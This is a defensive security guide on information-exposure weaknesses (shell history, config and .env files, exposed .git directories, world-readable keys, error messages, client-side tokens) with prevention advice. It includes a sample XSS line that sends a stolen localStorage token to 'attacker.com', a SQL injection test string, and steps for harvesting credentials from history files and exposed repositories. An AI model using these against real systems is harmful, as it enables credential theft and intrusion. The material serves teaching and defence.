# Information Exposure

## Overview

Information exposure vulnerabilities leak sensitive data through:
- **Secrets in logs**: Credentials stored in plaintext in application/system logs
- **Shell history**: Commands with passwords stored in .bash_history, .zsh_history
- **Configuration files**: API keys, database passwords in config files readable by attackers
- **World-readable secret files**: Files with overly permissive access (readable by everyone)
- **Source repositories**: .git folders accessible via web, exposing entire codebase
- **Error messages**: Stack traces revealing internals, file paths, database structure
- **Client-side storage**: API keys, tokens in JavaScript, localStorage
- **Metadata**: Comments in code, temp files, backup files

### Core Issue

**Information is power**: Secrets and configuration details enable attackers to:
- Forge authentication (API keys)
- Access databases (credentials)
- Pivot to other systems (private keys)
- Understand architecture (source code)
- Craft targeted attacks (file paths, software versions)

---

## 1. Secrets in Shell History

### What It Is

Shell commands are saved to history files (.bash_history, .zsh_history, PowerShell history) in plaintext, allowing access to any secrets typed in commands.

### Vulnerable Scenarios

**Scenario 1: Password in Command Line Flag**
```bash
# Attacker types command with password as flag
$ mysql -uadmin -pSecretPassword123 database

# Problem: Password stored in plaintext
$ cat ~/.bash_history
...
mysql -uadmin -pSecretPassword123 database
...

# Attacker gains: Username + password
```

**Scenario 2: API Key in Command**
```bash
# Developer exports API key
$ export API_KEY=sk-12345abcde67890fghij

# In history file:
$ cat ~/.bash_history
...
export API_KEY=sk-12345abcde67890fghij
...

# Attacker can use this API key
```

**Scenario 3: Database Connection String**
```bash
# DBA connects to database
$ psql postgresql://admin:SecurePass123@db.company.com/prod

# In history:
$ grep psql ~/.bash_history
psql postgresql://admin:SecurePass123@db.company.com/prod

# Full database credentials exposed
```

**Scenario 4: SSH Key Passphrase**
```bash
# Developer unlocks SSH key
$ ssh-keygen -p -N "OldPassphrase" -n "NewPassphrase" -f ~/.ssh/id_rsa

# In history:
$ cat ~/.bash_history
ssh-keygen -p -N "OldPassphrase" -n "NewPassphrase" -f ~/.ssh/id_rsa

# Passphrases visible to anyone reading history
```

**Scenario 5: History File Access**
```
Attacker gains access to system (SSH, RCE, etc.)
↓
Reads ~/.bash_history from multiple users
↓
Finds passwords, API keys, database credentials
↓
Lateral movement to other systems using compromised credentials
```

### Why It's Dangerous
- **Persistence**: History files permanent on disk
- **Wide Access**: Any user on system can potentially read history
- **Shared Systems**: Multiple users on same box can see each other's history
- **Full Credentials**: Complete username/password pairs
- **Automation Keys**: API keys and tokens usable by attackers
- **Lateral Movement**: Private keys to access other systems

### Prevention: Multiple Layers

✅ **Layer 1: Never Type Secrets in Commands**
```bash
# BAD: Password in command
mysql -uadmin -pSecretPassword123 database

# GOOD: Interactive prompt (doesn't go in history)
mysql -uadmin -p
# Then type password interactively

# GOOD: Use environment variables
export MYSQL_PWD="SecretPassword123"
mysql -uadmin database
# Then: unset MYSQL_PWD

# GOOD: Use .my.cnf (MySQL config file)
# File: ~/.my.cnf
[client]
user=admin
password=SecretPassword123
# chmod 600 ~/.my.cnf (readable only by owner)
```

✅ **Layer 2: Exclude Sensitive Commands from History**
```bash
# Option 1: Use space prefix (many shells don't save)
$ <space>mysql -uadmin -pSecretPassword123 database

# Option 2: Use HISTCONTROL (Bash)
export HISTCONTROL=ignoreboth
# ignorespace: don't save lines starting with space
# ignoredups: don't save duplicate lines

# Option 3: Clear history after sensitive commands
$ mysql -uadmin < script.sql
$ history -c  # Clear current session history
```

✅ **Layer 3: Secure History File Permissions**
```bash
# History files should be readable ONLY by owner
chmod 600 ~/.bash_history
chmod 600 ~/.zsh_history
chmod 600 ~/.bash_profile
chmod 600 ~/.ssh/id_rsa

# Verify permissions
ls -la ~/.*history
# Should show: -rw------- (owner read/write only)
```

✅ **Layer 4: Disable/Limit History**
```bash
# Disable history for sensitive sessions
bash --norc --noprofile  # No history, no profile

# Or limit history length
export HISTSIZE=50
export HISTFILESIZE=0  # Don't save to file

# Unset sensitive environment variables
unset API_KEY
unset DATABASE_PASSWORD
```

---

## 2. Secrets in Configuration Files

### What It Is

Configuration files contain database passwords, API keys, tokens, and other secrets with overly permissive access.

### Vulnerable Scenarios

**Scenario 1: Config Files World-Readable**
```
Production web app config file:
/app/config.php

File contents (readable by everyone):
<?php
$db_host = "db.internal.com";
$db_user = "prod_user";
$db_pass = "SuperSecretDatabasePassword123";
$api_key = "sk-abc123defghi456jkl";
$stripe_key = "sk_live_abcd1234efgh5678";
?>

Permissions:
-rw-r--r-- (readable by user, group, everyone)
       ↑
   WORLD-READABLE!

Attacker gains:
- Database credentials (pivot attack)
- API keys (impersonation)
- Stripe key (payment fraud)
```

**Scenario 2: Hardcoded Secrets in Source Code**
```python
# app.py
import requests

API_KEY = "sk-12345abcde67890fghij"
DATABASE_PASSWORD = "ProductionDBPass123"
SECRET_KEY = "this-is-my-flask-secret"

@app.route('/api/data')
def get_data():
    return requests.get(..., headers={'Authorization': f'Bearer {API_KEY}'})
```

**Scenario 3: Committed Secrets in Git**
```bash
$ git log --all --source --remotes=origin -S "password"
# Finds all commits containing "password"
# Returns old commits where secrets were added

$ git show <commit_hash>:app.py
# Shows file content from that commit
# Reveals hardcoded API key
```

**Scenario 4: .env Files Readable**
```
Production server:
/app/.env (should be SECRET)

File contents:
DATABASE_URL=postgresql://admin:SecretPass@db.prod.com/main
API_KEY=sk-prod-secret-key-12345
AWS_ACCESS_KEY=AKIA1234567890ABCDEF
AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
JWT_SECRET=your-secret-jwt-key

Permissions:
-rw-r--r-- (world-readable!)

Impact:
- Complete database access
- AWS account compromise
- API endpoint abuse
- JWT forgery
```

### Why It's Dangerous
- **Broad Access**: Often readable by multiple users/processes
- **Persistence**: Files stay on disk indefinitely
- **Git History**: Secrets persisted even if deleted later
- **Multiple Systems**: Same credentials used across environment
- **Automation**: Attackers use credentials for scripted attacks

### Prevention

✅ **Strategy 1: Proper File Permissions**
```bash
# Config files should be readable ONLY by owner
chmod 600 config.php
chmod 600 .env
chmod 600 app.conf

# Owned by specific user (not world)
chown appuser:appgroup config.php
chmod 600 config.php

# Verify
ls -la config.php
# -rw------- (owner read/write only, no group/world access)
```

✅ **Strategy 2: Environment Variables (Not Files)**
```python
# BAD: Hardcoded in code
API_KEY = "sk-12345abcde67890"

# GOOD: Read from environment
import os
API_KEY = os.getenv('API_KEY')
# Then: export API_KEY='sk-12345abcde67890' (in process only)
```

✅ **Strategy 3: Secrets Management Systems**
```bash
# Use dedicated secrets manager:
# - AWS Secrets Manager
# - HashiCorp Vault
# - Azure Key Vault
# - Kubernetes Secrets
# - 1Password / Bitwarden

# Example with Vault:
secret = vault.read('/secret/database/password')
connection = db.connect(password=secret)
```

✅ **Strategy 4: Git Best Practices**
```bash
# NEVER commit secrets
git add app.py     # OK
git add .env       # DON'T!

# Use .gitignore
echo ".env" >> .gitignore
echo "config.php" >> .gitignore
echo "secrets.yml" >> .gitignore

# Scan for secrets before commit
# Tool: git-secrets, detect-secrets, TruffleHog
git secrets --install
git secrets --scan
```

✅ **Strategy 5: Rotation & Auditing**
```python
# Regularly rotate secrets
# Every 30-90 days depending on criticality

# Audit access
log_secret_access = True
logger.info(f"API_KEY accessed by {user} at {timestamp}")

# Alert on anomalies
if secret_access_count > threshold:
    alert_security_team("Unusual secret access pattern")
```

---

## 3. Source Code Exposure: .git Accessible

### What It Is

The .git directory (Git repository) is accessible via HTTP/HTTPS, allowing attackers to download the entire source code and history.

### Vulnerable Scenario

**Scenario 1: .git Under Web Root**
```
Web server root: /var/www/html
├── index.html
├── app.js
└── .git/            ← Should NOT be here!
    ├── HEAD
    ├── config
    ├── objects/
    └── refs/

Attacker requests:
GET http://target.com/.git/HEAD
← Returns: ref: refs/heads/main
↓
GET http://target.com/.git/config
← Returns: Git config (repo URL, etc.)
↓
Attacker uses tools to download entire repo
tool-name: git-dumper, GitTools, dvcs-ripper
```

**Scenario 2: What Attacker Gains**
```
Full git repository contains:
1. ALL SOURCE CODE (current + all versions)
2. COMMIT HISTORY (every change ever made)
3. SECRETS in old commits (passwords in deleted code)
4. CREDENTIALS in comments
5. API endpoints (documented in code)
6. Database structure (schema files)
7. Configuration files
8. API keys (accidentally committed)
9. Architecture information
10. Developer comments and TODOs

Attacker can:
- Find vulnerabilities in source code
- Extract API keys from commits
- Find database credentials
- Discover hidden endpoints
- Understand application logic
- Find weak cryptography
- Locate hardcoded secrets
```

**Scenario 3: Git History Reveals Secrets**
```bash
$ git log --all --source --remotes=origin -S "password"
# Finds commit where password was added

$ git show <commit>:config.php
# Shows file from that commit
# If password was deleted later, it still exists in history!

$ git blame app.py
# Shows who added sensitive code

$ git diff <old>..<new>
# Shows what changed (including removed secrets)
```

### Real-World Example
```
Researcher discovers .git accessible on major website
Downloads entire repository
Finds in commit history:
  - AWS access key: AKIA1234567890ABCDEF
  - Database password: prod_db_pass_123
  - API keys for 10 third-party services
  - Admin account credentials

Uses credentials to:
1. Access AWS account (potential data theft)
2. Access production database
3. Access third-party APIs
4. Access admin panel

Result: Complete system compromise
```

### Why It's Dangerous
- **Complete Source Access**: Attackers see entire codebase
- **Historical Secrets**: Deleted secrets still in git history
- **Vulnerability Research**: Attackers study code for bugs
- **Credential Extraction**: API keys and passwords in commits
- **Architecture Details**: Complete application structure revealed
- **Easy Discovery**: Automated tools quickly find .git

### Prevention

✅ **Strategy 1: .git Not Under Web Root**
```
Proper directory structure:
/var/www/           (not served by web)
├── app/            (source code here)
│   ├── src/
│   ├── config/
│   └── .git/       ← NOT under /html

/var/www/html/      (web-served directory)
├── index.html
├── app.js
├── css/
└── images/

Attacker requests /.git/ → 404 (not found)
```

✅ **Strategy 2: Block .git in Web Server**
```nginx
# Nginx: Block .git access
location ~ /\.git {
    deny all;
    return 403;
}

location ~ /\.env {
    deny all;
    return 403;
}

location ~ /config {
    deny all;
    return 403;
}
```

```apache
# Apache: Block .git access
<FilesMatch "^\.git">
    Order allow,deny
    Deny from all
</FilesMatch>

<DirectoryMatch "\.git">
    Order allow,deny
    Deny from all
</DirectoryMatch>
```

✅ **Strategy 3: Remove Secrets from Git History**
```bash
# Option 1: Use BFG Repo-Cleaner (easiest)
bfg --delete-files config.php repo.git
bfg --replace-text passwords.txt repo.git
git reflog expire --expire=now --all
git gc --prune=now --aggressive

# Option 2: Use git-filter-branch
git filter-branch --tree-filter 'rm -f config.php' HEAD
# (Harder, need to force-push to all collaborators)

# After cleaning, force push:
git push origin --force --all
git push origin --force --tags
```

✅ **Strategy 4: Secure Commit Practices**
```bash
# NEVER commit secrets
# Before committing, check:
git diff --cached | grep -i "password\|api\|secret\|key"

# Use pre-commit hooks to prevent secrets
# File: .git/hooks/pre-commit
#!/bin/bash
git diff --cached | grep -i "password\|api.*key\|secret" && exit 1

chmod +x .git/hooks/pre-commit

# Use git-secrets tool
git secrets --install
git secrets --register-aws
git secrets --scan
```

✅ **Strategy 5: robots.txt & Security.txt**
```
robots.txt (security-through-obscurity):
User-agent: *
Disallow: /.git
Disallow: /backup
Disallow: /config
Disallow: /admin

NOTE: This doesn't actually prevent access,
but signals to legitimate crawlers
```

---

## 4. World-Readable Secret Files

### What It Is

Files containing secrets (SSH keys, API credentials, database passwords) have overly permissive access that allows anyone on the system to read them.

### Vulnerable Scenarios

**Scenario 1: SSH Private Key World-Readable**
```
SSH private key file:
~/.ssh/id_rsa

Permissions:
-rw-r--r-- (readable by everyone!)
     ↑
World-readable!

Attacker gains:
- SSH private key
- Can SSH to any server this key grants access to
- Lateral movement to other systems

Fix:
chmod 600 ~/.ssh/id_rsa
# Now only owner can read
-rw------- (owner only)
```

**Scenario 2: Database Connection Files**
```
~/.my.cnf (MySQL connection config)
~/.pgpass (PostgreSQL password file)

Contents:
[client]
user=admin
password=SecretPassword123

Permissions:
-rw-r--r-- (readable by everyone!)

Fix:
chmod 600 ~/.my.cnf
chmod 600 ~/.pgpass
```

**Scenario 3: AWS Credentials**
```
~/.aws/credentials

Contents:
[default]
aws_access_key_id=AKIA1234567890ABCDEF
aws_secret_access_key=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY

Permissions:
-rw-r--r-- (world-readable!)

Impact:
- Complete AWS account access
- Read/delete S3 buckets
- Manipulate databases
- Launch/terminate instances
- Incur AWS charges

Fix:
chmod 600 ~/.aws/credentials
```

### Prevention

✅ **Proper Permissions for Secret Files**
```bash
# SSH keys
chmod 700 ~/.ssh
chmod 600 ~/.ssh/id_rsa
chmod 644 ~/.ssh/authorized_keys
chmod 600 ~/.ssh/config

# Database credentials
chmod 600 ~/.my.cnf
chmod 600 ~/.pgpass
chmod 600 ~/.sqliterc

# API credentials
chmod 600 ~/.aws/credentials
chmod 600 ~/.gcloud/
chmod 600 ~/.docker/config.json

# Verification
ls -la ~/ | grep -E "^\-.*[^-].*[^-].*$"
# Should show no world-readable files

# Find world-readable secrets
find ~ -type f -perm -004 | grep -E "(secret|key|password|credential|token|ssh|aws|gcloud)"
```

---


## 5. Error Messages & Stack Traces

### What It Is

Error messages and stack traces reveal sensitive information: internal paths, software versions, database structure, function names, and sometimes credentials.

### Vulnerable Scenarios

**Scenario 1: SQL Error Reveals Database Structure**
```
Attacker submits: 1' OR '1'='1
Application returns error:

You have an error in your SQL syntax near:
"SELECT name, email, password FROM users WHERE id = 1' OR '1'='1"
Database: MySQL 5.7.3
Table: users
Columns: name, email, password
↑ Attacker learns database structure
```

**Scenario 2: Stack Trace Reveals Code**
```python
# Python app throws unhandled exception
Traceback (most recent call last):
  File "/app/handlers/user.py", line 42, in get_user
    user = db.query(User).filter_by(id=user_id).first()
    ↑ Reveals file path and query logic
  File "/app/db/models.py", line 15, in query
    return self.session.query(model)
  ...
  sqlite3.OperationalError: no such column: "password_hash"
  ↑ Reveals database schema
```

**Scenario 3: Path Disclosure**
```
Error message reveals:
File not found: /home/admin/app/config/database.yml
↑ Attacker learns:
  - Server username: admin
  - Full file path: /home/admin/app/config/
  - Config file exists: database.yml
  - Application location: /home/admin/app/
```

**Scenario 4: Version Disclosure**
```
Error message:
Apache/2.4.38 (Ubuntu)
WordPress 5.3.0
PHP 7.3.0
MySQL 8.0.1

Attacker knows:
- Apache 2.4.38 has known vulnerabilities (CVE-XXXX-XXXXX)
- WordPress 5.3.0 has plugin vulnerabilities
- PHP 7.3.0 is old, unpatched
- MySQL 8.0.1 has known bugs

Attacker targets known exploits for these versions
```

### Prevention

✅ **Custom Error Messages in Production**
```python
# BAD: Expose internals
try:
    result = process_data(user_input)
except Exception as e:
    return f"Error: {e}"  # Shows full traceback

# GOOD: Generic error message
try:
    result = process_data(user_input)
except Exception as e:
    logger.error(f"Error processing data: {e}")
    return "An error occurred. Please try again later."
```

✅ **Hide Version Information**
```nginx
# Nginx: Hide version
server_tokens off;

# Also hide in headers
add_header X-Powered-By "";
add_header Server "";
```

```apache
# Apache: Hide version
ServerTokens Prod
ServerSignature Off

# Remove header
Header always unset X-Powered-By
Header always unset X-AspNet-Version
```

✅ **Log Errors Internally, Not to User**
```python
# Secure error handling
try:
    database.query(sql)
except DatabaseError as e:
    # Log the REAL error (for debugging)
    logger.error(f"Database error: {e}\nSQL: {sql}\nUser: {user_id}")
    
    # Send GENERIC error to user
    return Response(
        status=500,
        body="Database error occurred"
    )
```

---

## 6. Client-Side Secret Exposure

### What It Is

Secrets (API keys, tokens, URLs) stored in JavaScript source, localStorage, sessionStorage, or other client-accessible locations.

### Vulnerable Scenarios

**Scenario 1: API Key in JavaScript**
```javascript
// NEVER do this:
const API_KEY = "sk-12345abcde67890fghij";

fetch(`/api/data?key=${API_KEY}`)
    .then(res => res.json())
    .then(data => console.log(data));

// Attacker:
// 1. Views page source (Ctrl+U)
// 2. Finds API_KEY
// 3. Uses it to call your API
// 4. Consumes your credits/quota
// 5. Performs unauthorized operations
```

**Scenario 2: Tokens in localStorage**
```javascript
// User logs in, token stored
localStorage.setItem('auth_token', response.token);

// XSS attack:
var stolen = localStorage.getItem('auth_token');
fetch('http://attacker.com/collect?token=' + stolen);

// Attacker has valid auth token
// Can impersonate user
```

**Scenario 3: Hardcoded API Endpoints**
```javascript
// Source reveals internal API structure
const API_URL = "https://internal-api.company.com/v1";
const endpoints = {
    users: "/admin/users",
    settings: "/admin/settings",
    debug: "/debug/vars"
};

// Attacker can now call these directly
```

### Prevention

✅ **Backend Proxy for API Calls**
```python
# Instead of frontend calling API directly with key:
# Frontend → Backend Proxy → Third-party API

# Backend (secure):
API_KEY = os.getenv('STRIPE_API_KEY')
stripe_client = Stripe(API_KEY)

# Frontend only calls your backend
fetch('/api/payment', {
    method: 'POST',
    body: JSON.stringify({amount: 100})
})
# Backend handles API call with key
```

✅ **Never Store Tokens in localStorage**
```javascript
// BAD: localStorage persists, XSS accessible
localStorage.setItem('token', token);

// GOOD: HttpOnly cookie (can't be accessed by JavaScript)
// Server sets: Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict

// Frontend never has token, only cookie
```

✅ **Keep API Keys Server-Side**
```
Frontend (public)
  - User ID
  - User preferences
  - Non-sensitive data

Backend (private)
  - API keys
  - Database credentials
  - Private keys
  - Encryption keys
```

---

## 7. Information Exposure Testing Checklist

### For Each Application:

✅ Are there secrets in shell history files?
✅ Are config files readable by unprivileged users?
✅ Is .git directory accessible via web?
✅ Are old API versions exposing secrets?
✅ Do error messages reveal internals?
✅ Are software versions disclosed in headers?
✅ Are SSH keys world-readable?
✅ Are API keys hardcoded in source code?
✅ Are credentials stored in .env files?
✅ Are secrets in git commit history?
✅ Is source code/comments revealing?
✅ Are temporary/backup files exposed?
✅ Is debugging information accessible?
✅ Are database schemas revealed in errors?
✅ Are API keys in client-side code/localStorage?

---

## 8. Real-World Information Exposure Examples

### .git Exposure
- **Multiple GitHub projects**: .git accessible, full source code available
- **Company websites**: Git repositories exposed, credentials found in history
- **Result**: Code review vulnerability research, credential theft

### Shell History Leaks
- **System breaches**: Attackers read .bash_history from compromised accounts
- **Credentials found**: Database passwords, API keys, SSH passphrases
- **Result**: Lateral movement to other systems

### Configuration File Exposure
- **World-readable configs**: Databases, AWS credentials exposed
- **Accidental commits**: Secrets pushed to public GitHub
- **Result**: Complete infrastructure compromise

### Error Message Disclosure
- **Stack traces online**: Errors logged to public error tracking
- **SQL injection discovery**: Database structure revealed in error messages
- **Result**: Targeted attacks on known vulnerabilities

---

## 9. Key Takeaways

✅ **Never type secrets in commands** (use interactive prompts or env vars)
✅ **Secure file permissions** (chmod 600 for secrets, 700 for directories)
✅ **Keep .git out of web root** (or block it with firewall rules)
✅ **Scan git history for secrets** (before pushing to public repos)
✅ **Hide error details in production** (log internally, generic message to user)
✅ **Don't hardcode secrets in source** (use environment variables or secrets manager)
✅ **Use API proxies** (backend calls APIs, frontend doesn't have keys)
✅ **Scan for exposed secrets** (git-secrets, truffleHog, detect-secrets)
✅ **Rotate credentials regularly** (every 30-90 days)
✅ **Audit file permissions** (regularly check world-readable files)
✅ **Use secrets manager** (Vault, AWS Secrets Manager, 1Password)
✅ **Monitor secret access** (alert on anomalies)

---

## 10. Tools for Discovery & Prevention

### Discovery Tools (What Attackers Use)
- **git-dumper**: Download entire .git repository
- **GitTools**: Git exploitation suite
- **TruffleHog**: Scan git history for secrets
- **detect-secrets**: Find secrets in code
- **git-secrets**: Prevent secrets from being committed
- **grep/ripgrep**: Search for common secret patterns
- **Shodan**: Find exposed services

### Prevention Tools
- **git-secrets**: Pre-commit hook to block secrets
- **detect-secrets**: Find secrets before commit
- **BFG Repo-Cleaner**: Remove secrets from git history
- **Vault**: Secrets management
- **AWS Secrets Manager**: AWS credential management
- **1Password / Bitwarden**: Credential management
- **SAST scanners**: Find hardcoded secrets in code

---

## Resources

**OWASP**: Sensitive Data Exposure
**CWE-200**: Information Exposure
**CWE-798**: Use of Hard-Coded Credentials
**CWE-532**: Insertion of Sensitive Information into Log File
**GitHub**: Security best practices for secret management
**Git Security**: Preventing accidental secrets in repos

---

**Sources**: ICYB_grp2_kb Wiki - (CLI)-‐-Command-Line-Interface.md, Web-Security.md
